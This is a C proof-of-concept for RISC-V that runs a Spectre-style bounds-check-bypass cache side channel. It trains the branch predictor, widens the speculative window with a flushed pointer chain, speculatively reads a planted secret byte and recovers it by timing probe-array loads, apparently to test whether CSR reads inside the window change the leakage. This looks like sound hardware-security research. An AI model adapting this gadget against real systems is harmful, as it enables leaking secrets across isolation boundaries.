#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>

/* CSRMODE: 0=none 1=fcsr 2=fflags 3=frm 4=cycle(counter, contrast) */
#ifndef CSRMODE
#define CSRMODE 0
#endif

static inline uint64_t rdcycle(void){ uint64_t x; asm volatile("rdcycle %0":"=r"(x)); return x; }

#define STRIDE 4096
#define NLINE  256
static uint8_t probe[NLINE*STRIDE];

#define FLUSHSZ (4*1024*1024)
static uint8_t flushbuf[FLUSHSZ];

/* pointer-chase bound: walking D flushed entries -> wide speculative window */
#define CHAIN_N 2048
static volatile size_t chainbuf[CHAIN_N];

static uint8_t data[8192];      /* data[0..15] in-bounds (=0); data[MAL_OFF]=V */
#define MAL_OFF 4096

volatile uint64_t sink;
volatile uint64_t csrsink;
static int D=8;

static void bigflush(void){
  volatile uint64_t s=0;
  for(int i=0;i<FLUSHSZ;i+=64) s+=flushbuf[i];
  sink+=s;
}
static inline size_t getbound(void){
  size_t i=0;
  for(int k=0;k<D;k++) i=chainbuf[i];
  return chainbuf[i];
}
static inline uint64_t timed_load(volatile uint8_t *p){
  uint64_t t0,t1; uint8_t v;
  asm volatile("fence");
  t0=rdcycle(); v=*p; asm volatile("fence"); t1=rdcycle();
  sink+=v; return t1-t0;
}
static inline void gadget(size_t x){
  if(x < getbound()){                  /* trained-taken; mispredicts for x=MAL_OFF */
    uint8_t val = data[x];             /* speculative secret read */
#if CSRMODE==1
    uint64_t cs; asm volatile("csrr %0, fcsr"  :"=r"(cs)::"memory"); csrsink+=cs;
#elif CSRMODE==2
    uint64_t cs; asm volatile("csrr %0, fflags":"=r"(cs)::"memory"); csrsink+=cs;
#elif CSRMODE==3
    uint64_t cs; asm volatile("csrr %0, frm"   :"=r"(cs)::"memory"); csrsink+=cs;
#elif CSRMODE==4
    uint64_t cs; asm volatile("csrr %0, cycle" :"=r"(cs)::"memory"); csrsink+=cs;
#endif
    sink += probe[(size_t)val * STRIDE];   /* transmit load (wrong-path) */
  }
}

int main(int argc,char**argv){
  int V      = argc>1?atoi(argv[1]):42;
  int CTRL   = argc>2?atoi(argv[2]):180;
  int NTRIAL = argc>3?atoi(argv[3]):40;
  int THRESH = argc>4?atoi(argv[4]):90;
  int NTRAIN = argc>5?atoi(argv[5]):12;
  D          = argc>6?atoi(argv[6]):8;

  memset(flushbuf,1,sizeof flushbuf);
  memset(probe,1,sizeof probe);
  memset(data,0,sizeof data);
  data[MAL_OFF]=(uint8_t)V;
  for(int i=0;i<CHAIN_N;i++) chainbuf[i]=i+1;   /* default forward */
  chainbuf[D]=16;                                /* after D hops, bound=16 */

  uint64_t fc; asm volatile("csrr %0, fcsr":"=r"(fc)::"memory");
  printf("csrmode=%d fcsr_arch=%llu V=%d CTRL=%d NTRIAL=%d THRESH=%d NTRAIN=%d D=%d\n",
         CSRMODE,(unsigned long long)fc,V,CTRL,NTRIAL,THRESH,NTRAIN,D);

  int hitV=0, hitC=0; long sumV=0,sumC=0; uint64_t minV=~0ull;
  for(int t=0;t<NTRIAL;t++){
    bigflush();
    for(int k=0;k<NTRAIN;k++) gadget((size_t)(k & 15));  /* train predictor -> taken */
    bigflush();                                          /* evict probe + chain to DRAM */
    gadget((size_t)MAL_OFF);                             /* attack: wide window, wrong path */
    uint64_t lv=timed_load(&probe[V*STRIDE]);
    uint64_t lc=timed_load(&probe[CTRL*STRIDE]);
    sumV+=lv; sumC+=lc; if(lv<minV)minV=lv;
    if(lv<THRESH) hitV++;
    if(lc<THRESH) hitC++;
  }
  printf("RESULT csrmode=%d hitV=%d/%d hitC=%d/%d avgLatV=%ld avgLatC=%ld minV=%llu\n",
         CSRMODE,hitV,NTRIAL,hitC,NTRIAL,sumV/NTRIAL,sumC/NTRIAL,(unsigned long long)minV);
  return 0;
}
